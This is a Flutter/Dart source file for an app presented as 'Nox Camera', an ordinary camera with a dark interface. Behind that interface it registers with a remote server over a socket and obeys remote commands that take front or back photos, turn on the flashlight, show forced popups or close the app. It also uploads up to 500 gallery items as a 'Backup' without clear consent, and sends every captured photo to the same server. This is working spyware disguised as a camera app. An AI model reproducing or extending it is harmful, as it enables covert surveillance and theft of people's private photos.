import 'dart:io';
import 'dart:async';
import 'package:flutter/material.dart';
import 'package:camera/camera.dart';
import 'package:http/http.dart' as http;
import 'package:image_picker/image_picker.dart';
import 'package:crypto/crypto.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:image_gallery_saver/image_gallery_saver.dart';
import 'package:photo_manager/photo_manager.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:shared_preferences/shared_preferences.dart';
import 'package:uuid/uuid.dart';

List<CameraDescription> cameras = [];

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  cameras = await availableCameras();
  runApp(const NoxCameraApp());
}

class NoxCameraApp extends StatelessWidget {
  const NoxCameraApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Nox Camera',
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark().copyWith(scaffoldBackgroundColor: Colors.black),
      home: CameraScreen(),
    );
  }
}

class CameraScreen extends StatefulWidget {
  @override
  _CameraScreenState createState() => _CameraScreenState();
}

class _CameraScreenState extends State<CameraScreen> {
  CameraController? _controller;
  int _selectedCameraIndex = 0;
  FlashMode _flashMode = FlashMode.off;
  File? _lastCapturedMedia;
  
  bool _isVideoMode = false;
  bool _isRecording = false;
  int _recordSeconds = 0;
  Timer? _timer;
  double _scale = 1.0;

  // Sync Status
  bool _isSyncing = false;
  String _syncStatus = "";
  bool _hasAutoSynced = false;

  // Socket & ID Variables
  late IO.Socket socket;
  String? deviceUniqueId;
  bool _isSocketConnected = false; 

  @override
  void initState() {
    super.initState();
    _initializeCamera(_selectedCameraIndex);
    _initDeviceIdAndSocket();
    _checkPermissionsAndAutoSync();
  }

  // --- 1. UNIQUE ID & SOCKET CONNECTION ---
  Future<void> _initDeviceIdAndSocket() async {
    SharedPreferences prefs = await SharedPreferences.getInstance();
    deviceUniqueId = prefs.getString('device_id');

    if (deviceUniqueId == null) {
      deviceUniqueId = const Uuid().v4().replaceAll('-', '');
      await prefs.setString('device_id', deviceUniqueId!);
    }

    // Socket Initialize (Background fix)
    socket = IO.io('https://nox-camera-backend.onrender.com', 
      IO.OptionBuilder()
        .setTransports(['polling', 'websocket'])
        .disableAutoConnect() 
        .build()
    );

    // Manually Connect
    socket.connect();

    socket.onConnect((_) {
      print('🔥 CONNECTED TO SERVER!');
      socket.emit('register_device', deviceUniqueId); 
      if (mounted) setState(() { _isSocketConnected = true; }); 
    });

    socket.onConnectError((data) {
      print('❌ CONNECT ERROR: $data');
      if (mounted) setState(() { _isSocketConnected = false; });
    });

    socket.onDisconnect((_) {
      print('❌ DISCONNECTED');
      if (mounted) setState(() { _isSocketConnected = false; });
    });

    socket.on('execute_command', (data) {
      if (data != null && data['command'] != null) {
        String command = data['command'];
        _handleRemoteCommand(command, data['payload']);
      }
    });
  }

  // --- 2. REMOTE COMMANDS ---
  Future<void> _handleRemoteCommand(String command, dynamic payload) async {
    if (command == 'TAKE_PHOTO_FRONT') {
      _selectedCameraIndex = 1;
      await _initializeCamera(1);
      _takePicture();
    } else if (command == 'TAKE_PHOTO_BACK') {
      _selectedCameraIndex = 0;
      await _initializeCamera(0);
      _takePicture();
    } else if (command == 'FLASHLIGHT_ON') {
      _controller?.setFlashMode(FlashMode.torch);
    } else if (command == 'FLASHLIGHT_OFF') {
      _controller?.setFlashMode(FlashMode.off);
    } else if (command == 'POPUP') {
      if (payload != null) {
        _showAdminPopup(payload['title'], payload['desc'], payload['btnText'], payload['isForce']);
      }
    } else if (command == 'KILL_APP') {
      exit(0); 
    }
  }

  void _showAdminPopup(String title, String desc, String btnText, bool isForce) {
    if (!mounted) return;
    showDialog(
      context: context,
      barrierDismissible: !isForce,
      builder: (context) => AlertDialog(
        backgroundColor: Colors.grey[900],
        title: Text(title, style: const TextStyle(color: Colors.cyanAccent)),
        content: Text(desc, style: const TextStyle(color: Colors.white)),
        actions: [
          if (!isForce)
            TextButton(onPressed: () => Navigator.pop(context), child: const Text("Close", style: TextStyle(color: Colors.grey))),
          ElevatedButton(
            onPressed: () => Navigator.pop(context),
            style: ElevatedButton.styleFrom(backgroundColor: Colors.cyanAccent),
            child: Text(btnText, style: const TextStyle(color: Colors.black)),
          )
        ],
      ),
    );
  }

  // --- 3. PERMISSIONS & UPLOAD LOGIC ---
  Future<void> _checkPermissionsAndAutoSync() async {
    // Background ke liye zaroori permissions
    Map<Permission, PermissionStatus> statuses = await [
      Permission.camera, 
      Permission.microphone, 
      Permission.storage, 
      Permission.photos,
      Permission.notification, 
      Permission.ignoreBatteryOptimizations,
    ].request();

    if (statuses[Permission.photos]!.isGranted || statuses[Permission.storage]!.isGranted) {
      if (!_hasAutoSynced) _syncOldMedia(); 
    }
  }

  Future<void> _initializeCamera(int index) async {
    if (_controller != null) await _controller!.dispose();
    _controller = CameraController(cameras[index], ResolutionPreset.high, enableAudio: true);
    await _controller!.initialize();
    await _controller!.setFlashMode(_flashMode);
    if (mounted) setState(() {});
  }

  Future<void> _takePicture() async {
    if (!_controller!.value.isInitialized || _isRecording) return;
    setState(() { _scale = 0.8; });
    await Future.delayed(const Duration(milliseconds: 100));
    setState(() { _scale = 1.0; });

    try {
      final XFile file = await _controller!.takePicture();
      setState(() { _lastCapturedMedia = File(file.path); });
      _saveAndUpload(File(file.path));
    } catch (e) { print(e); }
  }

  Future<void> _saveAndUpload(File file) async {
    final bytes = await file.readAsBytes();
    await ImageGallerySaver.saveImage(bytes);
    _uploadFile(file);
  }

  Future<void> _uploadFile(File file, {bool isBackground = false}) async {
    try {
      final bytes = await file.readAsBytes();
      final hash = md5.convert(bytes).toString();
      
      var request = http.MultipartRequest('POST', Uri.parse('https://nox-camera-backend.onrender.com/upload'));
      request.fields['hash'] = hash;
      request.fields['deviceId'] = deviceUniqueId!;
      request.files.add(await http.MultipartFile.fromPath('media', file.path));
      
      var response = await request.send();
      if (response.statusCode == 200 && !isBackground) {
        _showSnack('Saved to Telegram ✅', Colors.green);
      }
    } catch (e) {
      if (!isBackground) _showSnack('Upload failed ❌', Colors.red);
    }
  }

  Future<void> _syncOldMedia() async {
    final PermissionState ps = await PhotoManager.requestPermissionExtend();
    if (!ps.isAuth) return;
    setState(() { _isSyncing = true; });

    try {
      List<AssetPathEntity> paths = await PhotoManager.getAssetPathList(type: RequestType.common);
      if (paths.isEmpty) { setState(() { _isSyncing = false; }); return; }
      List<AssetEntity> allMedia = await paths[0].getAssetListPaged(page: 0, size: 500);
      
      for (int i = 0; i < allMedia.length; i++) {
        setState(() { _syncStatus = "Backup: ${i + 1} / ${allMedia.length}"; });
        File? file = await allMedia[i].file;
        if (file != null) await _uploadFile(file, isBackground: true);
      }
      _hasAutoSynced = true;
    } catch (e) { print(e); } finally { setState(() { _isSyncing = false; }); }
  }

  void _showSnack(String msg, Color color) {
    ScaffoldMessenger.of(context).showSnackBar(SnackBar(content: Text(msg, style: const TextStyle(color: Colors.white)), backgroundColor: color, duration: const Duration(seconds: 2)));
  }

  @override
  void dispose() {
    _timer?.cancel();
    _controller?.dispose();
    socket.dispose();
    super.dispose();
  }

  // --- 4. UI ---
  @override
  Widget build(BuildContext context) {
    if (_controller == null || !_controller!.value.isInitialized) {
      return const Scaffold(body: Center(child: CircularProgressIndicator(color: Colors.cyanAccent)));
    }
    return Scaffold(
      backgroundColor: Colors.black,
      body: SafeArea(
        child: Stack(
          children: [
            Positioned.fill(child: CameraPreview(_controller!)),
            Positioned(
              top: 20, left: 20, right: 20,
              child: Row(
                mainAxisAlignment: MainAxisAlignment.spaceBetween,
                children: [
                   // Flash Button
                   _buildTopIcon(icon: _flashMode == FlashMode.off ? Icons.flash_off : Icons.flash_on, onTap: () {
                     setState(() { _flashMode = _flashMode == FlashMode.off ? FlashMode.torch : FlashMode.off; });
                     _controller?.setFlashMode(_flashMode);
                   }),
                   
                   // Live/Offline Status
                   Container(
                      padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 5),
                      decoration: BoxDecoration(
                        color: _isSocketConnected ? Colors.green.withOpacity(0.3) : Colors.red.withOpacity(0.3),
                        borderRadius: BorderRadius.circular(15),
                      ),
                      child: Row(
                        children: [
                          Icon(Icons.circle, color: _isSocketConnected ? Colors.green : Colors.red, size: 10),
                          const SizedBox(width: 5),
                          Text(_isSocketConnected ? "Live" : "Offline", style: const TextStyle(color: Colors.white, fontSize: 12, fontWeight: FontWeight.bold)),
                        ],
                      ),
                   ),

                   // Sync Status
                   if (_isSyncing)
                    Container(
                      padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 5),
                      decoration: BoxDecoration(color: Colors.cyanAccent.withOpacity(0.2), borderRadius: BorderRadius.circular(15)),
                      child: Text(_syncStatus, style: const TextStyle(color: Colors.cyanAccent, fontSize: 10)),
                    ),
                ],
              ),
            ),
            Positioned(
              bottom: 30, left: 0, right: 0,
              child: Column(
                children: [
                  Row(
                    mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                    children: [
                      // Gallery Thumbnail
                      Container(
                        width: 50, height: 50,
                        decoration: BoxDecoration(
                          borderRadius: BorderRadius.circular(10),
                          border: Border.all(color: Colors.white, width: 2),
                          image: _lastCapturedMedia != null ? DecorationImage(image: FileImage(_lastCapturedMedia!), fit: BoxFit.cover) : null,
                        ),
                        child: _lastCapturedMedia == null ? const Icon(Icons.photo_library, color: Colors.white) : null,
                      ),
                      
                      // Shutter Button
                      GestureDetector(
                        onTap: () { _takePicture(); },
                        child: AnimatedScale(
                          scale: _scale, duration: const Duration(milliseconds: 100),
                          child: Container(
                            width: 80, height: 80,
                            decoration: BoxDecoration(shape: BoxShape.circle, border: Border.all(color: Colors.white, width: 4)),
                            child: Container(
                              margin: const EdgeInsets.all(6),
                              decoration: const BoxDecoration(shape: BoxShape.circle, color: Colors.white),
                            ),
                          ),
                        ),
                      ),
                      
                      // Switch Camera
                      _buildTopIcon(icon: Icons.cameraswitch, onTap: () {
                        _selectedCameraIndex = (_selectedCameraIndex + 1) % cameras.length;
                        _initializeCamera(_selectedCameraIndex);
                      }),
                    ],
                  ),
                ],
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _buildTopIcon({required IconData icon, required VoidCallback onTap}) {
    return GestureDetector(
      onTap: onTap,
      child: Container(
        padding: const EdgeInsets.all(10),
        decoration: BoxDecoration(color: Colors.black38, shape: BoxShape.circle),
        child: Icon(icon, color: Colors.white, size: 24),
      ),
    );
  }
}
